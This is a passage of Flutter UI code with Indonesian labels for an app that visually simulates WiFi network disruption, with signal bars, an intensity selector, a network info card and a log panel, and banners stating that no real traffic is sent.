            boxShadow: [
              BoxShadow(
                color: ink,
                offset: const Offset(3, 3),
                blurRadius: 0,
              ),
            ],
          ),
          child: Row(
            mainAxisAlignment: MainAxisAlignment.spaceBetween,
            mainAxisSize: MainAxisSize.min,
            children: [
              Flexible(
                child: Row(
                  mainAxisSize: MainAxisSize.min,
                  children: [
                    Container(
                      height: 8,
                      width: 8,
                      decoration: BoxDecoration(
                        color: isOffline
                            ? const Color(0xFFFBBF24)
                            : const Color(0xFF10B981),
                        shape: BoxShape.circle,
                        border: Border.all(color: ink, width: 1),
                      ),
                    ),
                    const SizedBox(width: 8),
                    Flexible(
                      child: Text(
                        net.label,
                        overflow: TextOverflow.ellipsis,
                        style: TextStyle(
                          fontFamily: 'CourierPrime',
                          package: 'google_fonts',
                          fontSize: 12,
                          fontWeight: FontWeight.bold,
                          color: ink,
                        ),
                      ),
                    ),
                    if (!isOffline && isSm) ...[
                      const SizedBox(width: 8),
                      Text(
                        net.band,
                        style: TextStyle(
                          fontFamily: 'PatrickHand',
                          package: 'google_fonts',
                          fontSize: 11.5,
                          fontWeight: FontWeight.bold,
                          color: inkFaint,
                        ),
                      ),
                    ],
                  ],
                ),
              ),
              const SizedBox(width: 12),
              Icon(Icons.keyboard_arrow_down, size: 18, color: ink),
            ],
          ),
        ),
      ),
    );
  }

  // Banner peringatan miring dengan garis bawah bergelombang (decoration-wavy)
  Widget _buildWarningBanner() {
    return Transform.rotate(
      angle: -0.006,
      child: Container(
        decoration: BoxDecoration(
          color: const Color(0xFFFEF9C3),
          borderRadius: const BorderRadius.only(
            topLeft: Radius.circular(4),
            topRight: Radius.circular(18),
            bottomRight: Radius.circular(6),
            bottomLeft: Radius.circular(16),
          ),
          border: Border(
            left: const BorderSide(color: Color(0xFFD97706), width: 6),
            top: BorderSide(color: ink, width: 2),
            right: BorderSide(color: ink, width: 2),
            bottom: BorderSide(color: ink, width: 2),
          ),
          boxShadow: [
            BoxShadow(color: ink, offset: const Offset(3, 3), blurRadius: 0),
          ],
        ),
        padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 12),
        child: Row(
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            const Padding(
              padding: EdgeInsets.only(top: 2),
              child: Icon(
                Icons.warning_amber_rounded,
                size: 20,
                color: Color(0xFFB45309),
              ),
            ),
            const SizedBox(width: 12),
            Expanded(
              child: Text.rich(
                TextSpan(
                  children: [
                    TextSpan(
                      text: "Hanya untuk testing pribadi.",
                      style: TextStyle(
                        fontFamily: 'PatrickHand',
                        package: 'google_fonts',
                        fontSize: 15,
                        fontWeight: FontWeight.bold,
                        color: ink,
                        decoration: TextDecoration.underline,
                        decorationStyle: TextDecorationStyle.wavy,
                        decorationColor: const Color(0xFFD97706),
                        decorationThickness: 1.5,
                      ),
                    ),
                    TextSpan(
                      text:
                          " Fitur ini mensimulasikan gangguan jaringan WiFi secara visual untuk keperluan demo & edukasi — tidak ada trafik asli yang dikirim.",
                      style: TextStyle(
                        fontFamily: 'PatrickHand',
                        package: 'google_fonts',
                        fontSize: 15,
                        color: inkSoft,
                        height: 1.35,
                      ),
                    ),
                  ],
                ),
              ),
            ),
          ],
        ),
      ),
    );
  }

  Widget _buildLeftColumn() => Column(
        children: [
          _buildSignalStage(),
          const SizedBox(height: 20),
          _buildControlPanel(),
        ],
      );

  Widget _buildRightColumn() => Column(
        children: [
          _buildNetworkInfoCard(),
          const SizedBox(height: 20),
          _buildSimulationLog(),
        ],
      );

  // Footer — padanan <footer> di index.html
  Widget _buildFooter(bool isSm) {
    return Column(
      children: [
        _DashedLine(
          color: ink.withOpacity(0.2),
          strokeWidth: 2,
          dashWidth: 6,
          dashSpace: 4,
        ),
        const SizedBox(height: 20),
        if (isSm)
          Row(
            mainAxisAlignment: MainAxisAlignment.spaceBetween,
            children: [
              Expanded(
                child: Text(
                  "Browser tidak dapat membaca SSID/router asli secara aman; seluruh data bersifat simulasi.",
                  style: TextStyle(
                    fontFamily: 'CourierPrime',
                    package: 'google_fonts',
                    fontSize: 11,
                    fontWeight: FontWeight.bold,
                    color: inkFaint,
                  ),
                ),
              ),
              const SizedBox(width: 16),
              Text(
                "WiFi Internal · Sketchbook UI",
                style: TextStyle(
                  fontFamily: 'CourierPrime',
                  package: 'google_fonts',
                  fontSize: 11,
                  fontWeight: FontWeight.bold,
                  color: inkFaint,
                ),
              ),
            ],
          )
        else
          Column(
            children: [
              Text(
                "Browser tidak dapat membaca SSID/router asli secara aman; seluruh data bersifat simulasi.",
                textAlign: TextAlign.center,
                style: TextStyle(
                  fontFamily: 'CourierPrime',
                  package: 'google_fonts',
                  fontSize: 11,
                  fontWeight: FontWeight.bold,
                  color: inkFaint,
                ),
              ),
              const SizedBox(height: 6),
              Text(
                "WiFi Internal · Sketchbook UI",
                textAlign: TextAlign.center,
                style: TextStyle(
                  fontFamily: 'CourierPrime',
                  package: 'google_fonts',
                  fontSize: 11,
                  fontWeight: FontWeight.bold,
                  color: inkFaint,
                ),
              ),
            ],
          ),
      ],
    );
  }

  // =============== SIGNAL STAGE (dengan Selotip Kuning di Atas) ===============
  Widget _buildSignalStage() {
    final isOffline = routerIp == "-" || routerIp == "Error";
    final net = _activeNetwork;
    final signalBars = _getSignalBars(_rssi);
    final signalLabel = _getSignalLabel(_rssi);

    return Padding(
      padding: const EdgeInsets.only(top: 6),
      child: Stack(
        clipBehavior: Clip.none,
        children: [
          Container(
            decoration: BoxDecoration(
              color: paperCard,
              border: Border.all(color: ink, width: 2),
              borderRadius: sketchRadiusA,
              boxShadow: [
                BoxShadow(
                  color: ink,
                  offset: const Offset(3, 4),
                  blurRadius: 0,
                ),
              ],
            ),
            child: ClipRRect(
              borderRadius: sketchRadiusA,
              child: Column(
                children: [
                  // Header stage: Status dot, SSID highlight, Band badge, dBm + label, 4 Signal Bars
                  Padding(
                    padding: const EdgeInsets.symmetric(
                      horizontal: 20,
                      vertical: 14,
                    ),
                    child: Row(
                      children: [
                        Expanded(
                          child: Row(
                            children: [
                              Container(
                                height: 10,
                                width: 10,
                                decoration: BoxDecoration(
                                  color: isOffline
                                      ? const Color(0xFFFBBF24)
                                      : (isKilling
                                          ? red
                                          : const Color(0xFF10B981)),
                                  shape: BoxShape.circle,
                                  border: Border.all(color: ink, width: 1.5),
                                ),
                              ),
                              const SizedBox(width: 10),
                              Flexible(
                                child: Container(
                                  padding: const EdgeInsets.symmetric(
                                    horizontal: 6,
                                    vertical: 1,
                                  ),
                                  color: isKilling
                                      ? const Color(0xFFFEE2E2)
                                      : const Color(0xFFEDE9FE),
                                  child: Text(
                                    _scanning
                                        ? "Memindai jaringan..."
                                        : ssid,
                                    overflow: TextOverflow.ellipsis,
                                    style: TextStyle(
                                      fontFamily: 'ArchitectsDaughter',
                                      package: 'google_fonts',
                                      fontSize: 16,
                                      fontWeight: FontWeight.bold,
                                      color: ink,
                                    ),
                                  ),
                                ),
                              ),
                              if (!isOffline && !_scanning) ...[
                                const SizedBox(width: 8),
                                Container(
                                  padding: const EdgeInsets.symmetric(
                                    horizontal: 8,
                                    vertical: 2,
                                  ),
                                  decoration: BoxDecoration(
                                    color: paper,
                                    borderRadius: BorderRadius.circular(6),
                                    border: Border.all(color: ink, width: 1.5),
                                    boxShadow: [
                                      BoxShadow(
                                        color: ink,
                                        offset: const Offset(1.5, 1.5),
                                        blurRadius: 0,
                                      ),
                                    ],
                                  ),
                                  child: Text(
                                    net.band,
                                    style: TextStyle(
                                      fontFamily: 'CourierPrime',
                                      package: 'google_fonts',
                                      fontSize: 10.5,
                                      fontWeight: FontWeight.bold,
                                      color: violet,
                                    ),
                                  ),
                                ),
                              ],
                            ],
                          ),
                        ),
                        const SizedBox(width: 10),
                        // dBm + Label Kualitas Sinyal + 4 Bar
                        Row(
                          children: [
                            Column(
                              crossAxisAlignment: CrossAxisAlignment.end,
                              children: [
                                Text(
                                  _rssi != null ? "$_rssi dBm" : "— dBm",
                                  style: TextStyle(
                                    fontFamily: 'CourierPrime',
                                    package: 'google_fonts',
                                    fontSize: 12,
                                    fontWeight: FontWeight.bold,
                                    color: ink,
                                    height: 1.1,
                                  ),
                                ),
                                const SizedBox(height: 2),
                                Text(
                                  signalLabel,
                                  style: TextStyle(
                                    fontFamily: 'PatrickHand',
                                    package: 'google_fonts',
                                    fontSize: 12,
                                    fontWeight: FontWeight.bold,
                                    color: inkSoft,
                                    height: 1.1,
                                  ),
                                ),
                              ],
                            ),
                            const SizedBox(width: 10),
                            _SignalBars(
                              activeBars: signalBars,
                              isKilling: isKilling,
                              pulse: _pulse,
                            ),
                          ],
                        ),
                      ],
                    ),
                  ),

                  _DashedLine(
                    color: ink.withOpacity(0.2),
                    strokeWidth: 2,
                    dashWidth: 6,
                    dashSpace: 4,
                  ),

                  // Kanvas visual stage (238px mobile / 264px sm+)
                  Container(
                    color: paperSoft,
                    height: MediaQuery.of(context).size.width >= 640
                        ? 264
                        : 238,
                    width: double.infinity,
                    child: _StageCanvas(
                      isKilling: isKilling,
                      isOffline: isOffline,
                      deviceIp: ip == "-" ? "—" : ip,
                      routerIp:
                          routerIp == "-" ? "Tidak tersedia" : routerIp,
                      frequency: frequency,
                      currentPpsText: _fmtNum(_currentPps),
                      latency: _latency,
                      intensityLabel: _activeIntensity.label,
                      waveAmp: _activeIntensity.waveAmp,
                      particleRate: _activeIntensity.particleRate,
                      pulse: _pulse,
                      ink: ink,
                      inkSoft: inkSoft,
                      red: red,
                      violet: violet,
                    ),
                  ),

                  _DashedLine(
                    color: ink.withOpacity(0.25),
                    strokeWidth: 2,
                    dashWidth: 6,
                    dashSpace: 4,
                  ),

                  // Footer 3 metrik dengan pemisah vertikal putus-putus
                  Container(
                    color: paper,
                    child: IntrinsicHeight(
                      child: Row(
                        children: [
                          Expanded(
                            child: Padding(
                              padding: const EdgeInsets.symmetric(
                                horizontal: 16,
                                vertical: 14,
                              ),
                              child: Column(
                                crossAxisAlignment: CrossAxisAlignment.start,
                                children: [
                                  Text(
                                    "PAKET VIRTUAL",
                                    style: TextStyle(
                                      fontFamily: 'PatrickHand',
                                      package: 'google_fonts',
                                      fontSize: 12,
                                      fontWeight: FontWeight.bold,
                                      color: inkSoft,
                                      letterSpacing: 0.6,
                                    ),
                                  ),
                                  const SizedBox(height: 2),
                                  Text(
                                    _fmtNum(_packetsSent),
                                    style: TextStyle(
                                      fontFamily: 'ArchitectsDaughter',
                                      package: 'google_fonts',
                                      fontSize: 19,
                                      fontWeight: FontWeight.bold,
                                      color: ink,
                                    ),
                                  ),
                                ],
                              ),
                            ),
                          ),
                          _DashedVerticalLine(
                            color: ink.withOpacity(0.2),
                            strokeWidth: 2,
                            dashHeight: 5,
                            dashSpace: 4,
                          ),
                          Expanded(
                            child: Padding(
                              padding: const EdgeInsets.symmetric(
                                horizontal: 16,
                                vertical: 14,
                              ),
                              child: Column(
                                crossAxisAlignment: CrossAxisAlignment.start,
                                children: [
                                  Text(
                                    "LATENSI SIM.",
                                    style: TextStyle(
                                      fontFamily: 'PatrickHand',
                                      package: 'google_fonts',
                                      fontSize: 12,
                                      fontWeight: FontWeight.bold,
                                      color: inkSoft,
                                      letterSpacing: 0.6,
                                    ),
                                  ),
                                  const SizedBox(height: 2),
                                  if (_latency != null)
                                    Text.rich(
                                      TextSpan(
                                        children: [
                                          TextSpan(
                                            text: "$_latency",
                                            style: TextStyle(
                                              fontFamily: 'ArchitectsDaughter',
                                              package: 'google_fonts',
                                              fontSize: 19,
                                              fontWeight: FontWeight.bold,
                                              color: (isKilling &&
                                                      _latency! > 150)
                                                  ? red
                                                  : isKilling
                                                      ? const Color(0xFFB45309)
                                                      : ink,
                                            ),
                                          ),
                                          TextSpan(
                                            text: " ms",
                                            style: TextStyle(
                                              fontFamily: 'CourierPrime',
                                              package: 'google_fonts',
                                              fontSize: 12,
                                              fontWeight: FontWeight.bold,
                                              color: inkSoft,
                                            ),
                                          ),
                                        ],
                                      ),
                                    )
                                  else
                                    Text(
                                      "—",
                                      style: TextStyle(
                                        fontFamily: 'ArchitectsDaughter',
                                        package: 'google_fonts',
                                        fontSize: 19,
                                        fontWeight: FontWeight.bold,
                                        color: const Color(0xFF78738A),
                                      ),
                                    ),
                                ],
                              ),
                            ),
                          ),
                          _DashedVerticalLine(
                            color: ink.withOpacity(0.2),
                            strokeWidth: 2,
                            dashHeight: 5,
                            dashSpace: 4,
                          ),
                          Expanded(
                            child: Padding(
                              padding: const EdgeInsets.symmetric(
                                horizontal: 16,
                                vertical: 14,
                              ),
                              child: Column(
                                crossAxisAlignment: CrossAxisAlignment.start,
                                children: [
                                  Text(
                                    "DURASI",
                                    style: TextStyle(
                                      fontFamily: 'PatrickHand',
                                      package: 'google_fonts',
                                      fontSize: 12,
                                      fontWeight: FontWeight.bold,
                                      color: inkSoft,
                                      letterSpacing: 0.6,
                                    ),
                                  ),
                                  const SizedBox(height: 2),
                                  Text(
                                    _fmtDur(_elapsed),
                                    style: TextStyle(
                                      fontFamily: 'ArchitectsDaughter',
                                      package: 'google_fonts',
                                      fontSize: 19,
                                      fontWeight: FontWeight.bold,
                                      color: ink,
                                    ),
                                  ),
                                ],
                              ),
                            ),
                          ),
                        ],
                      ),
                    ),
                  ),
                ],
              ),
            ),
          ),

          // Efek selotip kuning di bagian atas kartu (padanan .sketch-tape::before)
          Positioned(
            top: -10,
            left: 0,
            right: 0,
            child: IgnorePointer(
              child: Center(
                child: Transform.rotate(
                  angle: -0.028,
                  child: Container(
                    width: 96,
                    height: 20,
                    decoration: BoxDecoration(
                      color: const Color(0xFFFDE047).withOpacity(0.65),
                      boxShadow: [
                        BoxShadow(
                          color: ink.withOpacity(0.1),
                          offset: const Offset(0, 1),
                          blurRadius: 2,
                        ),
                      ],
                    ),
                    child: Row(
                      mainAxisAlignment: MainAxisAlignment.spaceBetween,
                      children: [
                        _DashedVerticalLine(
                          color: ink.withOpacity(0.25),
                          strokeWidth: 2,
                          dashHeight: 3,
                          dashSpace: 3,
                        ),
                        _DashedVerticalLine(
                          color: ink.withOpacity(0.25),
                          strokeWidth: 2,
                          dashHeight: 3,
                          dashSpace: 3,
                        ),
                      ],
                    ),
                  ),
                ),
              ),
            ),
          ),
        ],
      ),
    );
  }

  // =============== KONTROL SIMULASI (dengan Selector Intensitas) ===============
  Widget _buildControlPanel() {
    final isOffline = routerIp == "-" || routerIp == "Error";
    final preset = _activeIntensity;

    return Container(
      decoration: BoxDecoration(
        color: paperCard,
        border: Border.all(color: ink, width: 2),
        borderRadius: sketchRadiusB,
        boxShadow: [
          BoxShadow(color: ink, offset: const Offset(3, 4), blurRadius: 0),
        ],
      ),
      padding: const EdgeInsets.all(20),
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.start,
        children: [
          // Header
          Row(
            mainAxisAlignment: MainAxisAlignment.spaceBetween,
            children: [
              Flexible(
                child: Text(
                  "Kontrol Simulasi",
                  style: TextStyle(
                    fontFamily: 'ArchitectsDaughter',
                    package: 'google_fonts',
                    fontSize: 16,
                    fontWeight: FontWeight.bold,
                    color: ink,
                  ),
                ),
              ),
              Text(
                isOffline ? "Target: —" : "Target: $routerIp",
                style: TextStyle(
                  fontFamily: 'CourierPrime',
                  package: 'google_fonts',
                  fontSize: 11,
                  fontWeight: FontWeight.bold,
                  color: inkSoft,
                ),
              ),
            ],
          ),
          const SizedBox(height: 16),

          // Selector Intensitas Paket Virtual (Ringan / Sedang / Tinggi)
          Row(
            mainAxisAlignment: MainAxisAlignment.spaceBetween,
            children: [
              Text(
                "Intensitas Paket Virtual",
                style: TextStyle(
                  fontFamily: 'PatrickHand',
                  package: 'google_fonts',
                  fontSize: 14,
                  fontWeight: FontWeight.bold,
                  color: inkSoft,
                ),
              ),
              Text(
                "~${_fmtNum(preset.minPps)}–${_fmtNum(preset.maxPps)} pkt/s",
                style: TextStyle(
                  fontFamily: 'CourierPrime',
                  package: 'google_fonts',
                  fontSize: 11,
                  fontWeight: FontWeight.bold,
                  color: inkSoft,
                ),
              ),
            ],
          ),
          const SizedBox(height: 8),
          Container(
            padding: const EdgeInsets.all(6),
            decoration: BoxDecoration(
              color: paper,
              borderRadius: BorderRadius.circular(12),
              border: Border.all(color: ink, width: 2),
            ),
            child: Row(
              children: _intensityPresets.map((item) {
                final active = item.key == _intensityKey;
                final activeBg = isKilling ? red : violet;
                return Expanded(
                  child: GestureDetector(
                    onTap: () => _handleIntensityChange(item.key),
                    child: AnimatedContainer(
                      duration: const Duration(milliseconds: 160),
                      height: 32,
                      decoration: BoxDecoration(
                        color: active ? activeBg : Colors.transparent,
                        borderRadius: BorderRadius.circular(8),
                        border: Border.all(
                          color: active ? ink : Colors.transparent,
                          width: 1.5,
                        ),
                        boxShadow: active
                            ? [
                                BoxShadow(
                                  color: ink,
                                  offset: const Offset(1.5, 1.5),
                                  blurRadius: 0,
                                ),
                              ]
                            : null,
                      ),
                      child: Center(
                        child: Text(
                          item.label,
                          style: TextStyle(
                            fontFamily: 'PatrickHand',
                            package: 'google_fonts',
                            fontSize: 14,
                            fontWeight: FontWeight.bold,
                            color: active ? Colors.white : inkSoft,
                          ),
                        ),
                      ),
                    ),
                  ),
                );
              }).toList(),
            ),
          ),

          const SizedBox(height: 20),

          // Tombol CTA besar Start / Stop Simulation
          _SketchCtaButton(
            isKilling: isKilling,
            onTap: _toggleSimulation,
          ),

          // Progress bar arsiran spidol + laju paket dinamis saat berjalan
          AnimatedCrossFade(
            duration: const Duration(milliseconds: 280),
            crossFadeState: isKilling
                ? CrossFadeState.showSecond
                : CrossFadeState.showFirst,
            firstChild: const SizedBox(width: double.infinity),
            secondChild: Padding(
              padding: const EdgeInsets.only(top: 14),
              child: Column(
                children: [
                  Container(
                    height: 12,
                    width: double.infinity,
                    decoration: BoxDecoration(
                      color: paper,
                      borderRadius: BorderRadius.circular(999),
                      border: Border.all(color: ink, width: 2),
                    ),
                    child: ClipRRect(
                      borderRadius: BorderRadius.circular(999),
                      child: CustomPaint(
                        painter: _MarkerHatchBar(animation: _scanbar),
                      ),
                    ),
                  ),
                  const SizedBox(height: 8),
                  Row(
                    mainAxisAlignment: MainAxisAlignment.spaceBetween,
                    children: [
                      Text(
                        "Mengirim paket virtual...",
                        style: TextStyle(
                          fontFamily: 'CourierPrime',
                          package: 'google_fonts',
                          fontSize: 11,
                          fontWeight: FontWeight.bold,
                          color: const Color(0xFFB91C1C),
                        ),
                      ),
                      Text(
                        "${_fmtNum(_currentPps)} pkt/s",
                        style: TextStyle(
                          fontFamily: 'CourierPrime',
                          package: 'google_fonts',
                          fontSize: 11,
                          fontWeight: FontWeight.bold,
                          color: inkSoft,
                        ),
                      ),
                    ],
                  ),
                ],
              ),
            ),
          ),

          const SizedBox(height: 20),

          // Catatan SIMULATION MODE dengan border putus-putus
          _DashedRRectBox(
            borderColor: ink.withOpacity(0.35),
            strokeWidth: 1.5,
            radius: 12,
            backgroundColor: paper,
            padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 10),
            child: Row(
              children: [
                Icon(Icons.verified_user_outlined, size: 16, color: violet),
                const SizedBox(width: 10),
                Expanded(
                  child: Text.rich(
                    TextSpan(
                      children: [
                        TextSpan(
                          text: "SIMULATION MODE",
                          style: TextStyle(
                            fontFamily: 'CourierPrime',
                            package: 'google_fonts',
                            fontSize: 11,
                            fontWeight: FontWeight.bold,
                            color: violet,
                          ),
                        ),
                        TextSpan(
                          text: " — tidak ada paket jaringan yang dikirim.",
                          style: TextStyle(
                            fontFamily: 'CourierPrime',
                            package: 'google_fonts',
                            fontSize: 11,
                            color: inkSoft,
                            height: 1.35,
                          ),
                        ),
                      ],
                    ),
                  ),
                ),
              ],
            ),
          ),
        ],
      ),
    );
  }

  // =============== KARTU INFORMASI JARINGAN ===============
  Widget _buildNetworkInfoCard() {
    final isRouterMissing = routerIp == "-" || routerIp == "Error";
    final isFreqMissing = frequency == "-";
    final net = _activeNetwork;

    return Container(
      decoration: BoxDecoration(
        color: paperCard,
        border: Border.all(color: ink, width: 2),
        borderRadius: sketchRadiusB,
        boxShadow: [
          BoxShadow(color: ink, offset: const Offset(3, 4), blurRadius: 0),
        ],
      ),
      child: ClipRRect(
        borderRadius: sketchRadiusB,
        child: Column(
          children: [
            // Header
            Padding(
              padding: const EdgeInsets.symmetric(horizontal: 20, vertical: 14),
              child: Row(
                mainAxisAlignment: MainAxisAlignment.spaceBetween,
                children: [
                  Flexible(
                    child: Column(
                      crossAxisAlignment: CrossAxisAlignment.start,
                      children: [
                        Text(
                          "Informasi Jaringan",
                          style: TextStyle(
                            fontFamily: 'ArchitectsDaughter',
                            package: 'google_fonts',
                            fontSize: 16,
                            fontWeight: FontWeight.bold,
                            color: ink,
                          ),
                        ),
                        Text(
                          "Parameter antarmuka lokal (virtual)",
                          style: TextStyle(
                            fontFamily: 'PatrickHand',
                            package: 'google_fonts',
                            fontSize: 13,
                            color: inkSoft,
                          ),
                        ),
                      ],
                    ),
                  ),
                  const SizedBox(width: 10),
                  Transform.rotate(
                    angle: -0.035,
                    child: Container(
                      padding: const EdgeInsets.symmetric(
                        horizontal: 8,
                        vertical: 3,
                      ),
                      decoration: BoxDecoration(
                        color: const Color(0xFFEDE9FE),
                        borderRadius: BorderRadius.circular(6),
                        border: Border.all(color: ink, width: 1.5),
                        boxShadow: [
                          BoxShadow(
                            color: ink,
                            offset: const Offset(1.5, 1.5),
                            blurRadius: 0,
                          ),
                        ],
                      ),
                      child: Text(
                        _scanning ? "SCANNING" : "DEMO DATA",
                        style: TextStyle(
                          fontFamily: 'CourierPrime',
                          package: 'google_fonts',
                          fontSize: 10,
                          fontWeight: FontWeight.bold,
                          color: violet,
                          letterSpacing: 1.0,
                        ),
                      ),
                    ),
                  ),
                ],
              ),
            ),

            _DashedLine(
              color: ink.withOpacity(0.2),
              strokeWidth: 2,
              dashWidth: 6,
              dashSpace: 4,
            ),

            // 4 baris utama dengan skeleton shimmer saat scanning
            Padding(
              padding: const EdgeInsets.symmetric(horizontal: 20),
              child: Column(
                children: [
                  _infoRow(
                    icon: Icons.wifi,
                    label: "SSID",
                    value: ssid,
                    unavailable: ssid == "-" || ssid == "Error",
                    onCopy: ssid,
                  ),
                  _DashedLine(
                    color: ink.withOpacity(0.2),
                    strokeWidth: 1,
                    dashWidth: 5,
                    dashSpace: 4,
                  ),
                  _infoRow(
                    icon: Icons.public,
                    label: "IP Address",
                    value: ip,
                    unavailable: ip == "-" || ip == "Error",
                    onCopy: ip,
                  ),
                  _DashedLine(
                    color: ink.withOpacity(0.2),
                    strokeWidth: 1,
                    dashWidth: 5,
                    dashSpace: 4,
                  ),
                  _infoRow(
                    icon: Icons.show_chart,
                    label: "Frequency",
                    value: "$frequency MHz",
                    sub: isFreqMissing ? null : "${net.band} · ${net.channel}",
                    unavailable: isFreqMissing,
                  ),
                  _DashedLine(
                    color: ink.withOpacity(0.2),
                    strokeWidth: 1,
                    dashWidth: 5,
                    dashSpace: 4,
                  ),
                  _infoRow(
                    icon: Icons.router,
                    label: "Router IP",
                    value: routerIp,
                    sub: isRouterMissing ? "Tidak tersedia" : "Gateway",
                    unavailable: isRouterMissing,
                    onCopy: isRouterMissing ? null : routerIp,
                  ),
                ],
              ),
            ),

            _DashedLine(
              color: ink.withOpacity(0.2),
              strokeWidth: 2,
              dashWidth: 6,
              dashSpace: 4,
            ),

            // Metrik sekunder 2x2
            Container(
              color: paper,
              padding: const EdgeInsets.symmetric(horizontal: 20, vertical: 14),
              child: Column(
                children: [
                  Row(
                    children: [
                      Expanded(
                        child: _secondaryItem("SECURITY", net.security),
                      ),
                      const SizedBox(width: 16),
                      Expanded(child: _secondaryItem("BSSID", net.bssid)),
                    ],
                  ),
                  const SizedBox(height: 12),
                  Row(
                    children: [
                      Expanded(
                        child: _secondaryItem("LINK SPEED", net.linkSpeed),
                      ),
                      const SizedBox(width: 16),
                      Expanded(child: _secondaryItem("SUBNET", net.subnet)),
                    ],
                  ),
                ],
              ),
            ),
          ],
        ),
      ),
    );
  }

  Widget _infoRow({
    required IconData icon,
    required String label,
    required String value,
    String? sub,
    bool unavailable = false,
    String? onCopy,
  }) {
    return Container(
      constraints: const BoxConstraints(minHeight: 54),
      padding: const EdgeInsets.symmetric(vertical: 10),
      child: Row(
        children: [
          Container(
            height: 32,
            width: 32,
            decoration: BoxDecoration(
              color: paper,
              borderRadius: const BorderRadius.only(
                topLeft: Radius.circular(45),
                topRight: Radius.circular(55),
                bottomRight: Radius.circular(48),
                bottomLeft: Radius.circular(52),
              ),
              border: Border.all(color: ink, width: 1.8),
              boxShadow: [
                BoxShadow(
                  color: ink,
                  offset: const Offset(1.5, 1.5),
                  blurRadius: 0,
                ),
              ],
            ),
            child: Icon(icon, size: 16, color: ink),
          ),
          const SizedBox(width: 12),
          Text(
            label,
            style: TextStyle(
              fontFamily: 'PatrickHand',
              package: 'google_fonts',
              fontSize: 15,
              fontWeight: FontWeight.bold,
              color: inkSoft,
            ),
          ),
          const Spacer(),
          if (_scanning)
            _SkeletonShimmer(
              animation: _shimmer,
              width: 112,
              height: 16,
            )
          else ...[
            Flexible(
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.end,
                children: [
                  Text(
                    value,
                    overflow: TextOverflow.ellipsis,
                    style: TextStyle(
                      fontFamily: 'CourierPrime',
                      package: 'google_fonts',
                      fontSize: 13.5,
                      fontWeight: FontWeight.bold,
                      color: unavailable ? const Color(0xFFB45309) : ink,
                    ),
                  ),
                  if (sub != null)
                    Text(
                      sub,
                      style: TextStyle(
                        fontFamily: 'CourierPrime',
                        package: 'google_fonts',
                        fontSize: 10.5,
                        fontWeight: FontWeight.bold,
                        color: unavailable
                            ? const Color(0xFFD97706)
                            : const Color(0xFF6E6880),
                      ),
                    ),
                ],
              ),
            ),
            if (onCopy != null) ...[
              const SizedBox(width: 8),
              _CopyButton(value: onCopy, dialController: _dialController),
            ] else
              const SizedBox(width: 36),
          ],
        ],
      ),
    );
  }

  Widget _secondaryItem(String label, String value) {
    return Column(
      crossAxisAlignment: CrossAxisAlignment.start,
      children: [
        Text(
          label,
          style: TextStyle(
            fontFamily: 'PatrickHand',
            package: 'google_fonts',
            fontSize: 11.5,
            fontWeight: FontWeight.bold,
            color: inkFaint,
            letterSpacing: 0.8,
          ),
        ),
        const SizedBox(height: 2),
        if (_scanning)
          Padding(
            padding: const EdgeInsets.only(top: 2),
            child: _SkeletonShimmer(
              animation: _shimmer,
              width: 80,
              height: 14,
            ),
          )
        else
          Text(
            value,
            overflow: TextOverflow.ellipsis,
            style: TextStyle(
              fontFamily: 'CourierPrime',
              package: 'google_fonts',
              fontSize: 12,
              fontWeight: FontWeight.bold,
              color: ink,
            ),
          ),
      ],
    );
  }

  // =============== LOG AKTIVITAS ===============
  Widget _buildSimulationLog() {
    return Container(
      decoration: BoxDecoration(
        color: paperCard,
        border: Border.all(color: ink, width: 2),
        borderRadius: sketchRadiusA,
        boxShadow: [
          BoxShadow(color: ink, offset: const Offset(3, 4), blurRadius: 0),
        ],
      ),
      child: ClipRRect(
        borderRadius: sketchRadiusA,
        child: Column(
          children: [
            Padding(
              padding: const EdgeInsets.symmetric(horizontal: 18, vertical: 12),
              child: Row(
                children: [
                  Icon(Icons.terminal, size: 16, color: ink),
                  const SizedBox(width: 10),
                  Text(
                    "Log Aktivitas",
                    style: TextStyle(
                      fontFamily: 'ArchitectsDaughter',
                      package: 'google_fonts',
                      fontSize: 16,
                      fontWeight: FontWeight.bold,
                      color: ink,
                    ),
                  ),
                  const SizedBox(width: 10),
                  Container(
                    padding: const EdgeInsets.symmetric(
                      horizontal: 10,
                      vertical: 2,
                    ),
                    decoration: BoxDecoration(
                      color: paper,
                      borderRadius: BorderRadius.circular(999),
                      border: Border.all(color: ink, width: 1.5),
                      boxShadow: [
                        BoxShadow(
                          color: ink,
                          offset: const Offset(1.5, 1.5),
                          blurRadius: 0,
                        ),
                      ],
                    ),
                    child: Row(
                      mainAxisSize: MainAxisSize.min,
                      children: [
                        AnimatedBuilder(
                          animation: _pulse,
                          builder: (_, __) => Opacity(
                            opacity: isKilling ? _pulse.value : 1.0,
                            child: Container(
                              height: 8,
                              width: 8,
                              decoration: BoxDecoration(
                                color: isKilling
                                    ? red
                                    : const Color(0xFFD4D4D8),
                                shape: BoxShape.circle,
                                border: Border.all(color: ink, width: 1),
                              ),
                            ),
                          ),
                        ),
                        const SizedBox(width: 6),
                        Text(
                          isKilling ? "LIVE" : "IDLE",
                          style: TextStyle(
                            fontFamily: 'CourierPrime',
                            package: 'google_fonts',
                            fontSize: 10,
                            fontWeight: FontWeight.bold,
                            color: ink,
                            letterSpacing: 0.8,
                          ),
                        ),
                      ],
                    ),
                  ),
                  const Spacer(),
                  _SketchTextButton(
                    onPressed: _logs.isEmpty
                        ? null
                        : () => setState(() => _logs.clear()),
                    label: "Bersihkan",
                    icon: Icons.delete_outline,
                  ),
                ],
              ),
            ),
            _DashedLine(
              color: ink.withOpacity(0.2),
              strokeWidth: 2,
              dashWidth: 6,
              dashSpace: 4,
            ),
            Container(
              color: paperSoft,
              constraints: const BoxConstraints(minHeight: 180, maxHeight: 300),
              child: _logs.isEmpty
                  ? SizedBox(
                      height: 180,
                      child: Center(
                        child: Padding(
                          padding: const EdgeInsets.all(20),
                          child: Text(
                            "Log kosong — jalankan simulasi untuk melihat catatan virtual.",
                            textAlign: TextAlign.center,
                            style: TextStyle(
                              fontFamily: 'CourierPrime',
                              package: 'google_fonts',
                              fontSize: 11.5,
                              color: inkFaint,
                            ),
                          ),
                        ),
                      ),
                    )
                  : Scrollbar(
                      controller: _logScroll,
                      child: ListView.builder(
                        controller: _logScroll,
                        shrinkWrap: true,
                        padding: const EdgeInsets.symmetric(
                          horizontal: 18,
                          vertical: 12,
